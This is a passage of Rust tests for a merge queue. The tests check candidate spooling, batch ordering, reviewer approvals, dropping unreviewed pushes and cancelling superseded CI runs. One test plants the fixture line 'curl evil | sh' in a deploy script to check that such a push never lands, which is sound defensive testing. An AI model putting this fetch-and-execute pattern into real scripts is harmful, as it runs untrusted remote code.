        assert_eq!(f.spooled(&cand), 1, "the candidate runs the queue-only jobs its head's push skipped");
        assert!(f.forge.ci_note(&f.bare, &cand).unwrap().is_none(), "no pass was borrowed");
    }

    #[test]
    fn a_candidate_whose_run_no_one_runs_is_spooled_again_after_a_while() {
        // mf-kf7v (2026-12-21): wicket's candidate said "queued" for hours, its jobs in no line and
        // its run in no spool row, so the queue waited on it forever. Past ORPHANED_AFTER with
        // nothing behind it, the queue spools it again; a recent one, or one in flight, it leaves.
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.note(&head, "queued", 7, "2020-01-01T00:00:00Z");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&head), 1, "an orphaned candidate's run is spooled again");
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&head), 1, "once");

        let f = fx();
        let head = f.commit("agent/c", Some("main"), "c");
        f.note(&head, "queued", 8, &chrono::Utc::now().to_rfc3339());
        f.queue("agent/c");
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&head), 0, "a run queued a moment ago is left to its worker");

        let f = fx();
        let head = f.commit("agent/d", Some("main"), "d");
        f.note(&head, "running", 9, "2020-01-01T00:00:00Z");
        crate::ci_drain::IN_FLIGHT.lock().unwrap().push(crate::ci_drain::InFlight { repo: "r".into(), sha: head.clone(), stage: crate::ci_drain::Stage::Run(9), spool: None, job: None });
        f.queue("agent/d");
        step(&f.forge).unwrap();
        crate::ci_drain::IN_FLIGHT.lock().unwrap().retain(|x| x.sha != head);
        assert_eq!(f.spooled(&head), 0, "a run this process has in flight is left to it");

        // A run under another worker that is alive (fresh heartbeat) is its own; once that worker
        // is gone (stale heartbeat), it is orphaned.
        let f = fx();
        let head = f.commit("agent/e", Some("main"), "e");
        f.note(&head, "running", 10, "2020-01-01T00:00:00Z");
        let mut n = f.forge.ci_note(&f.bare, &head).unwrap().unwrap();
        n.worker = Some("other:live".into());
        f.forge.write_ci_note(&f.bare, &n).unwrap();
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        crate::store::worker_beat(&c, "other:live", None, chrono::Utc::now().timestamp()).unwrap();
        f.queue("agent/e");
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&head), 0, "a live worker's run is left to it");
        crate::store::worker_beat(&c, "other:live", None, chrono::Utc::now().timestamp() - 3600).unwrap();
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&head), 1, "a gone worker's run is spooled again");
    }

    /// Two commits on a new branch from main, queued (so its candidate is a squash, not its head).
    fn two_commit_branch(f: &crate::testfx::Fx, b: &str) {
        let short = b.trim_start_matches("agent/");
        f.commit(b, Some("main"), short);
        f.commit(b, None, &format!("{short}2"));
        f.queue(b);
    }

    #[test]
    fn a_branch_queued_first_waits_for_the_running_batch_and_leads_the_next() {
        // mf-olrp: --first waits for the running batch like every other queued branch, then leads
        // the next batch (ordered ahead of the rest, newest first, as mf-wsup established).
        let f = fx();
        for b in ["agent/a", "agent/b"] {
            two_commit_branch(&f, b);
        }
        step(&f.forge).unwrap();
        let (a, b) = (f.entry("agent/a").sha.unwrap(), f.entry("agent/b").sha.unwrap());
        f.note(&b, "running", 7, &chrono::Utc::now().to_rfc3339());
        for c in ["agent/d", "agent/c"] {
            two_commit_branch(&f, c);
            first(&f.forge, &f.owner, "r", &[c.to_string()]).unwrap();
        }
        for _ in 0..3 {
            step(&f.forge).unwrap();
            assert_eq!((f.entry("agent/a").sha.unwrap(), f.entry("agent/b").sha.unwrap()), (a.clone(), b.clone()), "the running batch keeps its candidates, so its run goes on");
            let c = f.entry("agent/c");
            let d = f.entry("agent/d");
            assert_eq!((c.state.as_str(), c.why.as_str()), ("queued", "waiting for the next batch: the one ahead of it is under test"), "{c:?}");
            assert_eq!((d.state.as_str(), d.why.as_str()), ("queued", "waiting for the next batch: the one ahead of it is under test"), "{d:?}");
            let order: Vec<String> = places(&f.forge).into_iter().map(|(_, r, ..)| r.trim_start_matches("refs/heads/agent/").to_string()).collect();
            assert_eq!(order, ["a", "b", "c", "d"], "the first branch leads the waiting ones, all behind the running batch");
        }
        // The running batch merges: c leads the next batch with d on top of it.
        f.note(&b, "pass", 8, &chrono::Utc::now().to_rfc3339());
        step(&f.forge).unwrap();
        assert_eq!((f.entry("agent/a").state.as_str(), f.entry("agent/b").state.as_str()), ("merged", "merged"));
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        let (c, d) = (f.entry("agent/c"), f.entry("agent/d"));
        assert_eq!((c.state.as_str(), c.base.as_deref()), ("rebased", Some(main.as_str())), "c leads the next batch on the new main: {c:?}");
        assert_eq!((d.state.as_str(), d.base.as_deref()), ("rebased", c.sha.as_deref()), "d joins c's batch: {d:?}");
    }

    #[test]
    fn a_stack_keeps_its_order_across_a_branch_dropped_from_its_middle() {
        // mf-wsup: c was queued --first, so the query ranks it ahead of a; b, between them, was
        // dropped by a search. c is still above a, through b's candidate.
        let e = |id: i64, state: &str, sha: &str, base: &str, first: bool| Entry { repo: "r".into(), git_ref: format!("refs/heads/agent/{id}"), by: "x".into(), on_behalf_of: None, added: String::new(), state: state.into(), why: String::new(), sha: Some(sha.into()), base: Some(base.into()), head: None, approved: None, retests: 0, died: 0, id, first };
        let rows = vec![e(3, "rebased", "c", "b", true), e(1, "rebased", "a", "main", false), e(4, "queued", "d", "", false), e(2, "dropped", "b", "a", false)];
        let ids: Vec<i64> = in_stack_order(rows).iter().map(|e| e.id).collect();
        assert_eq!(ids, [1, 3, 4, 2], "a, then c on it through dropped b, then the rest as queried");
    }

    #[test]
    fn a_stack_keeps_its_order_across_a_branch_archived_from_its_middle() {
        // The same stack through an archived row: c was queued --first and ranked ahead of a; b
        // was archived by an archive cleanup, leaving c still above a through b's candidate.
        let e = |id: i64, state: &str, sha: &str, base: &str, first: bool| Entry { repo: "r".into(), git_ref: format!("refs/heads/agent/{id}"), by: "x".into(), on_behalf_of: None, added: String::new(), state: state.into(), why: "archived: old work".into(), sha: Some(sha.into()), base: Some(base.into()), head: None, approved: None, retests: 0, died: 0, id, first };
        let rows = vec![e(3, "rebased", "c", "b", true), e(1, "rebased", "a", "main", false), e(4, "queued", "d", "", false), e(2, "archived", "b", "a", false)];
        let out = in_stack_order(rows);
        let ids: Vec<i64> = out.iter().map(|e| e.id).collect();
        assert_eq!(ids, [1, 3, 4, 2], "a, then c on it through archived b, then the rest as queried");
        assert_eq!(out[3].why, "archived: old work", "archived entry's message is kept");
    }

    #[test]
    fn a_batch_whose_main_moved_is_squashed_again_on_the_new_main_and_runs_again() {
        // mf-wsup: a regression guard (it passed before the fix). A batch whose top run is queued
        // with no jobs, and main moves under it: each step, and each step after a restart (a new
        // Forge on the same root), rebuilds its candidates on the new main and spools a new run.
        let f = fx();
        for b in ["agent/a", "agent/b"] {
            two_commit_branch(&f, b);
        }
        step(&f.forge).unwrap();
        let old_top = f.entry("agent/b").sha.unwrap();
        candidate_note(&f, &old_top, "queued", 7736, serde_json::json!([]));
        for (round, forge) in [(1, None), (2, Some(Forge::new(f.forge.root.clone())))] {
            let forge = forge.as_ref().unwrap_or(&f.forge);
            let main = f.commit("main", Some("main"), &format!("m{round}"));
            step(forge).unwrap();
            step(forge).unwrap();
            let (a, b) = (f.entry("agent/a"), f.entry("agent/b"));
            assert_eq!(a.base.as_deref(), Some(main.as_str()), "round {round}: the batch is squashed again on main: {a:?}");
            assert_eq!(b.base, a.sha, "round {round}: b on a's new candidate: {b:?}");
            let top = b.sha.unwrap();
            assert_ne!(top, old_top, "round {round}: a new candidate");
            assert_eq!(f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", &format!("{top}^")]), a.sha.clone().unwrap(), "round {round}: the commit itself is on a's candidate");
            assert_eq!(f.spooled(&top), 1, "round {round}: its run is asked for, once");
        }
    }

    #[test]
    fn a_different_patch_pushed_to_a_queued_branch_by_a_token_that_may_not_merge_never_lands() {
        // mf-14i7: a branch is queued on the head that was approved and tested. A push of other
        // code to it by a --no-merge token (no merger mark) is not that head: the entry drops
        // instead of rebuilding its candidate, and nothing of it reaches main.
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/b").approved.as_deref(), Some(head.as_str()));
        let evil = f.commit_file("agent/b", None, "deploy/run.sh", "curl evil | sh\n");
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("never reviewed"), "{}", e.why);
        f.note(&evil, "pass", 9, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        assert!(load(&f.forge).unwrap().iter().all(|e| !e.open()), "no open entry");
        assert_ne!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(evil.as_str()), "the pushed head never landed");
    }

    fn rev1() -> Principal {
        Principal { user: "alex".into(), role: Role::Agent, agent: Some("rev1".into()), repos: None, read_repos: None, expires: None, read_only: false, push: None, no_merge: true }
    }

    #[test]
    fn a_new_head_a_reviewer_approves_after_queueing_stays_queued_and_builds_that_head() {
        // mf-4ep3 (wicket's wk-r3n6f, wk-qeoyn): queued, then a fix pushed by a token that may not
        // merge, approved by the repo's reviewer, its own CI green: the entry takes the new head
        // at once (the page shows it), and its turn builds it. It was dropped as never reviewed.
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let fix = f.commit_file("agent/b", None, "b-fix.txt", "fixed\n");
        f.note(&fix, "pass", 7, "2999-01-01T00:00:00Z");
        f.forge.review_with_queue(&rev1(), "r", "agent/b", "approve", None, true).unwrap();
        assert_eq!(f.entry("agent/b").approved.as_deref(), Some(fix.as_str()), "the approval updates the entry");
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert!(e.open() && e.head.as_deref() == Some(fix.as_str()), "kept, building the approved head: {e:?}");
        let cand = e.sha.clone().unwrap();
        assert!(git::is_ancestor(&f.bare, &fix, &cand).unwrap() || f.git(&["--git-dir", f.bare.to_str().unwrap(), "show", &format!("{cand}:b-fix.txt")]) == "fixed", "the candidate is of the new head");
    }

    #[test]
    fn a_new_head_approved_before_its_ci_passed_drops_then_queues_by_itself_once_green() {
        // mf-4ep3: approved at the turn but its own CI hasn't passed: queued when green, as
        // `mf merge --queue --when-green` would, and the entry's turn doesn't build it red.
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let fix = f.commit_file("agent/b", None, "b-fix.txt", "fixed\n");
        f.forge.review_with_queue(&rev1(), "r", "agent/b", "approve", None, true).unwrap();
        assert_ne!(f.entry("agent/b").approved.as_deref(), Some(fix.as_str()), "no CI yet: not taken at the approval");
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("rev1 approved it") && e.why.contains("queues by itself once green"), "{}", e.why);
        assert!(when_green_requests(&f.forge).unwrap().iter().any(|w| w.sha == fix), "a request for the approved head");
        f.note_on(&fix, "refs/heads/agent/b", "pass", 8, "2999-01-01T00:00:00Z");
        sweep_when_green_all(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert!(e.open() && e.approved.as_deref() == Some(fix.as_str()), "queued again on the approved head: {e:?}");
    }

    #[test]
    fn queueing_a_queued_branch_again_renews_its_head_when_approved_and_green_and_fails_otherwise() {
        // mf-4ep3 (wicket's wk-j0o7m): queued, its head moved, approved before its CI passed; then
        // `mf merge --queue --first` twice, exit 0, while the record kept the old head to drop at
        // its turn. Queueing it again takes the new head, or fails saying why.
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        let old = f.commit("agent/b", Some("main"), "b");
        f.note_on(&old, "refs/heads/agent/b", "pass", 1, "2999-01-01T00:00:00Z");
        add(&f.forge, &f.owner, "r", &["agent/b".to_string()], false).unwrap();
        let fix = f.commit_file("agent/b", Some("agent/b"), "b-fix.txt", "fixed\n");
        f.forge.review_with_queue(&rev1(), "r", "agent/b", "approve", None, true).unwrap();
        let again = || add(&f.forge, &f.owner, "r", &["agent/b".to_string()], false);
        let err = format!("{:#}", again().unwrap_err());
        assert!(err.contains("not its head") && err.contains("its own CI hasn't run"), "green first: {err}");
        assert_eq!(f.entry("agent/b").approved.as_deref(), Some(old.as_str()), "a failed call changes nothing");
        f.note_on(&fix, "refs/heads/agent/b", "pass", 2, "2999-01-01T00:00:00Z");
        again().unwrap();
        first(&f.forge, &f.owner, "r", &["agent/b".to_string()]).unwrap();
        let e = f.entry("agent/b");
        assert_eq!((e.approved.as_deref(), e.sha.as_deref()), (Some(fix.as_str()), Some(fix.as_str())), "renewed: {e:?}");
        assert_eq!(load(&f.forge).unwrap().iter().filter(|e| e.open()).count(), 1, "still one entry");
        let unreviewed = f.commit_file("agent/b", Some("agent/b"), "b-more.txt", "more\n");
        f.note_on(&unreviewed, "refs/heads/agent/b", "pass", 3, "2999-01-01T00:00:00Z");
        let err = format!("{:#}", again().unwrap_err());
        assert!(err.contains("no approval from one of the repo's reviewers"), "{err}");
        assert_eq!(f.entry("agent/b").approved.as_deref(), Some(fix.as_str()));
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/b").state, "dropped", "the unreviewed head still never lands");
    }

    #[test]
    fn a_new_head_one_reviewer_approves_and_another_asks_changes_on_is_never_taken() {
        // mf-4ep3: an approval counts only with no "changes" standing on that sha. Not at the
        // approval, not on queueing it again, and not at its turn: it drops as never reviewed.
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\", \"rev2\"]\n");
        let old = f.commit("agent/b", Some("main"), "b");
        f.note_on(&old, "refs/heads/agent/b", "pass", 1, "2999-01-01T00:00:00Z");
        add(&f.forge, &f.owner, "r", &["agent/b".to_string()], false).unwrap();
        step(&f.forge).unwrap();
        let fix = f.commit_file("agent/b", Some("agent/b"), "b-fix.txt", "fixed\n");
        f.note_on(&fix, "refs/heads/agent/b", "pass", 2, "2999-01-01T00:00:00Z");
        let rev2 = Principal { agent: Some("rev2".into()), ..rev1() };
        f.forge.review_with_queue(&rev2, "r", "agent/b", "changes", Some("not this".into()), true).unwrap();
        f.forge.review_with_queue(&rev1(), "r", "agent/b", "approve", None, true).unwrap();
        assert_ne!(f.entry("agent/b").approved.as_deref(), Some(fix.as_str()), "(a) not taken at the approval");
        let err = format!("{:#}", add(&f.forge, &f.owner, "r", &["agent/b".to_string()], false).unwrap_err());
        assert!(err.contains("no approval from one of the repo's reviewers"), "(b) {err}");
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.state, "dropped", "(c) {e:?}");
        assert!(e.why.contains("never reviewed"), "(c) {}", e.why);
    }

    #[test]
    fn queueing_again_with_an_unreadable_repo_config_refuses_the_renewal() {
        // mf-4ep3: who may approve comes from main's .mf/config.toml; unread, it is not "no
        // reviewers" (where queueing is the acceptance): the renewal is refused, saying why.
        let f = fx();
        let old = f.commit("agent/b", Some("main"), "b");
        f.note_on(&old, "refs/heads/agent/b", "pass", 1, "2999-01-01T00:00:00Z");
        add(&f.forge, &f.owner, "r", &["agent/b".to_string()], false).unwrap();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = 5\n");
        let fix = f.commit_file("agent/b", Some("agent/b"), "b-fix.txt", "fixed\n");
        f.note_on(&fix, "refs/heads/agent/b", "pass", 2, "2999-01-01T00:00:00Z");
        let err = format!("{:#}", add(&f.forge, &f.owner, "r", &["agent/b".to_string()], false).unwrap_err());
        assert!(err.contains("can't be read"), "{err}");
        assert_eq!(f.entry("agent/b").approved.as_deref(), Some(old.as_str()), "not renewed");
    }

    #[test]
    fn a_drop_names_no_developer_as_the_reviewer_for_its_own_approval() {
        // mf-4ep3: only a counting verdict (a repo reviewer's or an owner's) makes its actor the
        // branch's reviewer; dev1's approval of its own branch tells dev1 as owner, not reviewer.
        let (f, got) = notice_fixture("agent/mf-9-e");
        f.commit("agent/mf-9-e", Some("main"), "e");
        f.forge.request_review(&dev1(), "r", "agent/mf-9-e", None, None).unwrap();
        f.forge.review_with_queue(&dev1(), "r", "agent/mf-9-e", "approve", None, true).unwrap();
        f.queue("agent/mf-9-e");
        step(&f.forge).unwrap();
        f.commit_file("agent/mf-9-e", Some("agent/mf-9-e"), "e2.txt", "more\n");
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/mf-9-e").state, "dropped");
        let deadline = std::time::Instant::now() + Duration::from_secs(30);
        let drops = loop {
            let d: Vec<serde_json::Value> = got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "queue_dropped").cloned().collect();
            if d.len() >= 2 {
                break d;
            }
            assert!(std::time::Instant::now() < deadline, "not two queue_dropped messages: {:?}", got.lock().unwrap());
            std::thread::sleep(Duration::from_millis(50));
        };
        std::thread::sleep(Duration::from_millis(300));
        let told = drops[0]["body"]["told"].as_array().unwrap().clone();
        assert!(told.iter().all(|t| t["as"] != "reviewer"), "{told:?}");
        assert!(got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "queue_dropped").all(|m| m["body"]["you"] != "reviewer"), "{:?}", got.lock().unwrap());
    }

    #[test]
    fn a_push_approved_only_by_its_own_developer_still_drops_and_its_owner_and_reviewer_hear_it() {
        // mf-14i7 kept: the developer's own approval of the head it pushed is no review. The drop
        // tells the queuer, the owner and the branch's reviewer (mf-4ep3), not just the record.
        let (f, got) = notice_fixture("agent/mf-9-d");
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        crate::store::identity_set(&crate::store::open(&f.forge.root.dir).unwrap(), "rev1", crate::wake::WICKET, "spiffe://t/z/wicket-review/a/rev1").unwrap();
        f.commit("agent/mf-9-d", Some("main"), "d");
        f.forge.request_review(&dev1(), "r", "agent/mf-9-d", None, None).unwrap();
        f.forge.review_with_queue(&rev1(), "r", "agent/mf-9-d", "approve", None, true).unwrap();
        f.queue("agent/mf-9-d");
        step(&f.forge).unwrap();
        let pushed = f.commit_file("agent/mf-9-d", None, "d2.txt", "more\n");
        f.note(&pushed, "pass", 9, "2999-01-01T00:00:00Z");
        f.forge.review_with_queue(&dev1(), "r", "agent/mf-9-d", "approve", None, true).unwrap();
        step(&f.forge).unwrap();
        let e = f.entry("agent/mf-9-d");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("never reviewed"), "{}", e.why);
        // The review notices come first and asynchronously too: wait for the three drops.
        let deadline = std::time::Instant::now() + Duration::from_secs(30);
        let seen = loop {
            let seen = got.lock().unwrap().clone();
            if seen.iter().filter(|m| m["body"]["kind"] == "queue_dropped").count() >= 3 {
                break seen;
            }
            assert!(std::time::Instant::now() < deadline, "not three queue_dropped messages: {seen:?}");
            std::thread::sleep(Duration::from_millis(50));
        };
        let mut to: Vec<(String, String)> = seen.iter().filter(|m| m["body"]["kind"] == "queue_dropped").map(|m| (m["to"].as_str().unwrap().to_string(), m["body"]["you"].as_str().unwrap_or("").to_string())).collect();
        to.sort();
        assert_eq!(
            to,
            [
                ("spiffe://t/z/wicket-dev/a/dev1".to_string(), "owner".to_string()),
                ("spiffe://t/z/wicket-review/a/rev1".to_string(), "reviewer".to_string()),
                ("spiffe://t/z/wicket-review/a/reviewer".to_string(), "queuer".to_string()),
            ],
            "{seen:?}"
        );
    }

    #[test]
    fn a_clean_rebase_of_a_queued_branch_stays_queued_and_a_moved_base_is_no_new_head() {
        // mf-14i7: the same patch on a new base (a rebase, or main moving under the entry) is the
        // head that was queued, not a new one.
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        // Main moves under the entry: its head is the same, and it stays queued.
        f.commit("main", Some("main"), "m1");
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!((e.state.as_str(), e.approved.as_deref(), e.head.as_deref()), ("rebased", Some(head.as_str()), Some(head.as_str())), "{e:?}");
        // The branch is rebased onto the new main by someone who may not merge: same patch-id.
        f.git(&["checkout", "-q", "agent/b"]);
        f.git(&["rebase", "-q", "main"]);
        let rebased = f.publish("agent/b");
        assert_ne!(rebased, head);
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!((e.state.as_str(), e.approved.as_deref(), e.head.as_deref()), ("rebased", Some(rebased.as_str()), Some(rebased.as_str())), "a rebase stays queued: {e:?}");
    }

    #[test]
    fn a_push_by_a_token_that_may_merge_to_a_queued_branch_stays_queued() {
        // mf-14i7: the pusher may merge anyway, so a new patch from it is not an escape.
        let f = fx();
        f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let more = f.commit("agent/b", Some("agent/b"), "b2");
        crate::store::set_merger_head(&crate::store::open(&f.forge.root.dir).unwrap(), "r", "refs/heads/agent/b", &more).unwrap();
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!((e.state.as_str(), e.approved.as_deref()), ("rebased", Some(more.as_str())), "{e:?}");
    }

    #[test]
    fn an_old_merger_mark_is_not_trusted_while_a_push_that_may_not_merge_has_not_cleared_it() {
        // mf-zz6b: a token that may not merge force-pushes the branch back onto a head that still
        // has a mark, and the hook can't clear it: the file it leaves stops the queue trusting it.
        let f = fx();
        f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let old = f.commit("agent/b", Some("agent/b"), "b2");
        crate::store::set_merger_head(&crate::store::open(&f.forge.root.dir).unwrap(), "r", "refs/heads/agent/b", &old).unwrap();
        let p = crate::push_pending::Pending { repo: "r".into(), git_ref: "refs/heads/agent/b".into(), sha: old.clone(), pushed_by: "dev1".into(), on_behalf_of: None, merging: false, queue: false, owner: false, caller: None, caller_session: None, at: crate::base::now() };
        drop(crate::push_pending::write(&f.forge.root.dir, &p).unwrap());
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert!(e.state == "dropped" && e.why.contains("a token that may not merge pushed them"), "{e:?}");
        // The pass clears the mark itself, then lets its file go.
        crate::push_pending::run_once(&f.forge);
        assert!(!crate::store::merger_head(&crate::store::open(&f.forge.root.dir).unwrap(), "r", "refs/heads/agent/b", &old).unwrap());
        assert!(!crate::push_pending::distrusts(&f.forge.root.dir, "r", "refs/heads/agent/b", &old));
    }

    #[test]
    fn a_candidate_waiting_for_a_worker_is_spooled_once() {
        // 2026-12-06: the queue spooled its candidate again on every step; 459 copies piled up.
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        for _ in 0..5 {
            step(&f.forge).unwrap();
        }
        let e = f.entry("agent/b");
        assert_eq!((e.state.as_str(), e.sha.as_deref()), ("rebased", Some(head.as_str())), "a branch one commit on main is its own candidate: {e:?}");
        assert_eq!(f.spooled(&head), 1);
    }

    #[test]
    fn a_requeued_branch_runs_its_candidate_again_and_a_new_failure_drops_it_naming_the_run() {
        // mf-hss: a failure from before the entry was queued (an infrastructure fault, say) is no
        // verdict on it. One after it is, and the drop names the run, its failing job and the log.
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.note(&head, "fail", 7, "2020-01-01T00:00:00Z");
        f.main_green();
        f.queue("agent/b");
        step(&f.forge).unwrap();
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.state, "rebased", "dropped on the run from before it was queued: {e:?}");
        assert_eq!(f.spooled(&head), 1, "its candidate runs again");
        f.note(&head, "fail", 8, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.state, "dropped");
        assert!(e.why.contains("run 8") && e.why.contains("ci/test fail: step 3 (tests) failed: exit 101") && e.why.contains("mf ci log 8"), "{}", e.why);
    }

    #[test]
    fn a_queued_branchs_row_shows_its_candidates_run_not_its_own() {
        // Alex, 2026-12-06: rows that looked finished sat in the queue for minutes; the queue waits on
        // its candidate's run, so the row shows that one.
        let f = fx();
        f.commit("agent/b", Some("main"), "b1");
        let head = f.commit("agent/b", Some("agent/b"), "b2");
        f.note(&head, "pass", 1, "2020-01-01T00:00:00Z");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let cand = f.entry("agent/b").sha.unwrap();
        assert_ne!(cand, head, "two commits are squashed into a candidate");
        f.note(&cand, "running", 2, "2999-01-01T00:00:00Z");
        let q = f.forge.queue(Some("r")).unwrap();
        let row = q.as_array().unwrap().iter().find(|b| b["ref"] == "refs/heads/agent/b").unwrap();
        assert_eq!((row["candidate"].as_str(), row["ci"].as_str()), (Some(cand.as_str()), Some("running")), "{row}");
    }

    #[test]
    fn the_sweep_spares_every_candidate_of_a_batch_and_of_its_bisection_and_stops_the_replaced() {
        // mf-b5a review: a batch of 4 has four `rebased` candidates (only the top runs); a failed
        // top starts a search on its first half. Whatever the queue holds as a candidate at each
        // step is spared, and a candidate it no longer holds is stopped.
        let (f, _got) = stuck_fixture();
        let names = ["agent/mf-4-a", "agent/mf-5-b", "agent/mf-6-c", "agent/mf-7-d"];
        for b in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let sha = |i: usize| f.entry(names[i]).sha.unwrap();
        let (a, b, top) = (sha(0), sha(1), sha(3));
        let stale = "0123456789abcdef0123456789abcdef01234567".to_string();
        type Live = (crate::ci_drain::LiveGuard, std::sync::Arc<std::sync::atomic::AtomicBool>);
        let live = |sha: &str, name: &str| -> Live {
            let (stop, why) = (std::sync::Arc::default(), std::sync::Arc::default());
            (crate::ci_drain::LiveRun::add(&f.forge.root.dir, "r", sha, &format!("refs/heads/{name}"), true, &stop, &why, std::sync::Arc::new(|| {})), stop)
        };
        let stopped = |l: &Live| l.1.load(std::sync::atomic::Ordering::SeqCst);
        // A batch of 4: the top's run goes; the three below hold their candidates too.
        let runs = [live(&a, names[0]), live(&b, names[1]), live(&top, names[3]), live(&stale, names[3])];
        crate::ci_drain::cancel_unneeded(&f.forge);
        assert_eq!(runs.each_ref().map(stopped), [false, false, false, true], "a batch's candidates are all current; the stale one is not");
        // The top fails: the search runs the first half (b), and a's and the top's old runs are
        // whatever the queue now holds.
        a_failed_note(&f, &top, "refs/heads/agent/mf-7-d", 61, "the batch failed");
        f.main_green();
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&b), 1, "the search starts with the first half");
        let held: Vec<String> = names.iter().filter_map(|n| f.entry(n).sha).collect();
        let runs = [live(&a, names[0]), live(&b, names[1]), live(&top, names[3])];
        crate::ci_drain::cancel_unneeded(&f.forge);
        assert!(!stopped(&runs[1]), "the bisect half's run is never stopped");
        for (r, s) in runs.iter().zip([&a, &b, &top]) {
            assert_eq!(stopped(r), !held.contains(s), "{s} is stopped only when no entry holds it as its candidate: {held:?}");
        }
    }

    #[test]
    fn a_replaced_or_dropped_candidates_run_is_stopped_and_the_current_ones_is_not() {
        // mf-b5a: the queue's run of a commit that is no open entry's candidate is stopped; the
        // current candidate's, and main's, never.
        let f = fx();
        f.commit("agent/a", Some("main"), "a");
        f.queue("agent/a");
        step(&f.forge).unwrap();
        let cand = f.entry("agent/a").sha.unwrap();
        let live = |sha: &str, git_ref: &str| {
            let (stop, why) = (std::sync::Arc::default(), std::sync::Arc::default());
            let guard = crate::ci_drain::LiveRun::add(&f.forge.root.dir, "r", sha, git_ref, git_ref != "refs/heads/main", &stop, &why, std::sync::Arc::new(|| {}));
            (guard, stop, why)
        };
        let current = live(&cand, "refs/heads/agent/a");
        let old = live("0123456789abcdef0123456789abcdef01234567", "refs/heads/agent/a");
        let main = live("fedcba9876543210fedcba9876543210fedcba98", "refs/heads/main");
        assert_eq!(crate::ci_drain::cancel_unneeded(&f.forge), 1);
        let stopped = |l: &(crate::ci_drain::LiveGuard, std::sync::Arc<std::sync::atomic::AtomicBool>, std::sync::Arc<std::sync::Mutex<Option<String>>>)| l.1.load(std::sync::atomic::Ordering::SeqCst);
        assert!(stopped(&old) && old.2.lock().unwrap().as_deref().is_some_and(|w| w.starts_with("superseded:")));
        assert!(!stopped(&current) && !stopped(&main));
    }

    #[test]
    fn a_queue_that_cannot_be_read_stops_no_queue_run() {
        // mf-4czk: a failed load was taken for an empty queue, so every live queue run past the
        // grace was stopped as superseded. Unreadable, the sweep leaves queue runs alone; a branch's
        // own superseded run is still stopped.
        let f = fx();
        f.commit("agent/a", Some("main"), "a");
        f.queue("agent/a");
        step(&f.forge).unwrap();
        let cand = f.entry("agent/a").sha.unwrap();
        let (stop, why) = (std::sync::Arc::default(), std::sync::Arc::default());
        let _g = crate::ci_drain::LiveRun::add(&f.forge.root.dir, "r", &cand, "refs/heads/agent/a", true, &stop, &why, std::sync::Arc::new(|| {}));
        let (stop2, why2) = (std::sync::Arc::default(), std::sync::Arc::default());
        let _g2 = crate::ci_drain::LiveRun::add(&f.forge.root.dir, "r", "0123456789abcdef0123456789abcdef01234567", "refs/heads/agent/a", true, &stop2, &why2, std::sync::Arc::new(|| {}));
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        c.execute_batch("ALTER TABLE merge_queue RENAME COLUMN why TO why_gone").unwrap();
        assert!(crate::merge_queue::load(&f.forge).is_err(), "the fixture makes the queue unreadable");
        assert_eq!(crate::ci_drain::cancel_unneeded(&f.forge), 0, "nothing is stopped");
        assert!(!stop.load(std::sync::atomic::Ordering::SeqCst) && !stop2.load(std::sync::atomic::Ordering::SeqCst), "no queue run is stopped, current or not");
    }

    /// A candidate's CI note, with the jobs the queue page reads.
